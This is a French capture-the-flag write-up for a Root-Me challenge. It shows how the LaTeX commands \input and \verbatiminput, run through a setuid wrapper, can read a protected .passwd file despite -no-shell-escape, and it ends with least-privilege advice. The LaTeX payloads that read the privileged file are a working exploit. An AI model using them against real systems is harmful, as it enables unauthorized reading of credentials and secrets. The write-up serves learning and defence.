# [Root-Me] App - Script — LaTeX - Input

---

## 1. Analyse du code / comportement

```bash
    #!/usr/bin/env bash
     
    if [[ $# -ne 1 ]]; then
        echo "Usage : ${0} TEX_FILE"
    fi
     
    if [[ -f "${1}" ]]; then
        TMP=$(mktemp -d)
        cp "${1}" "${TMP}/main.tex"
     
        # Compilation
        echo "[+] Compilation ..."
        timeout 5 /usr/bin/pdflatex \
            -halt-on-error \
            -output-format=pdf \
            -output-directory "${TMP}" \
            -no-shell-escape \
            "${TMP}/main.tex" > /dev/null
     
        timeout 5 /usr/bin/pdflatex \
            -halt-on-error \
            -output-format=pdf \
            -output-directory "${TMP}" \
            -no-shell-escape \
            "${TMP}/main.tex" > /dev/null
     
        chmod u+w "${TMP}/main.tex"
        rm "${TMP}/main.tex"
        chmod 750 -R "${TMP}"
        if [[ -f "${TMP}/main.pdf" ]]; then
            echo "[+] Output file : ${TMP}/main.pdf"
        else
            echo "[!] Compilation error, your logs : ${TMP}/main.log"
        fi
    else
        echo "[!] Can't access file ${1}"
    fi
```

Ici le code ne nous apprend pas grand chose d'exploitable, no-shell-escape bloque les possibilités d'utiliser des commandes shell dans notre fichier .tex, ce qui va être intéressant c'est plutôt les autres fichiers du dossier :

```bash
app-script-ch23@challenge02:~$ ls -la
total 676
drwxr-x---  2 app-script-ch23-cracked app-script-ch23           4096 déc.  10  2021 .
drwxr-xr-x 25 root                    root                      4096 sept.  5  2023 ..
-r-xr-x---  1 app-script-ch23-cracked app-script-ch23            893 déc.  10  2021 ch23.sh
-rw-r-----  1 root                    root                        43 déc.  10  2021 .git
-r--------  1 app-script-ch23-cracked app-script-ch23-cracked     93 déc.  10  2021 .passwd
-r--------  1 root                    root                       802 déc.  10  2021 ._perms
-rwsr-x---  1 app-script-ch23-cracked app-script-ch23         661788 déc.  10  2021 setuid-wrapper
-r--r-----  1 app-script-ch23-cracked app-script-ch23            262 déc.  10  2021 setuid-wrapper.c
app-script-ch23@challenge02:~$ cat setuid-wrapper.c
#include <unistd.h>

/* setuid script wrapper */

int main(int arc, char** arv) {
    char *argv[] = { "/bin/bash", "-p", "/challenge/app-script/ch23/ch23.sh", arv[1] , NULL };
    setreuid(geteuid(), geteuid());
    execve(argv[0], argv, NULL);
    return 0;
}

```
On pourra utiliser setuid-wrapper pour lancer le script en tant que app-script-ch23-cracked. Et par conséquent avoir les droits pour lire .passwd

---

## 2. LaTeX

Le LaTeX (que je ne connaissais que de nom jusqu'à la découverte de ce challenge) est un "langage" permettant de mettre en forme des documents, un sorte de langage descriptif.

Comme tout langage, LaTeX possède des "commandes" dont une très intéressante \input{fichier} qui permet d'inclure un fichier dans un fichier .tex.

Puisqu'on a les droits, faisons le avec .passwd.

---

## 3. Exploitation

```LaTeX
\documentclass[11pt]{report}
\begin{document}
    \input{/challenge/app-script/ch23/.passwd}
\end{document}
```

Résultat :

```text
The flag is commented on the next line :
Did you get it ?
```

Oups, le flag est dans un commentaire, pas de soucis ! \verbatiminput pemet d'afficher le texte brut. Contraitement à \input qui interprète le code LaTeX du fichier.

Nouvel exploit :

```LaTeX
\documentclass[11pt]{report}
\usepackage{verbatim}
\begin{document}
    \verbatiminput{/challenge/app-script/ch23/.passwd}
\end{document}
```
Le résultat :

```text
The flag is commented on the next line :
% ******************
Did you get it ?
```
Parfait !

Explication :
- `La commande fonctionne car setuid_wrapper donne les droit à LaTeX pour lire .passwd`

---

## 4. Solution

Appliquer le principe du moindre privilège et ne jamais donner plus de droit que nécéssaire à LaTeX.

Ne jamais compiler des documents contrôlés par un utilisateur avec des privilèges élevés.

La désactivation de -shell-escape est une bonne mesure de sécurité, mais elle ne suffit pas à empêcher les accès non autorisés aux fichiers.

---
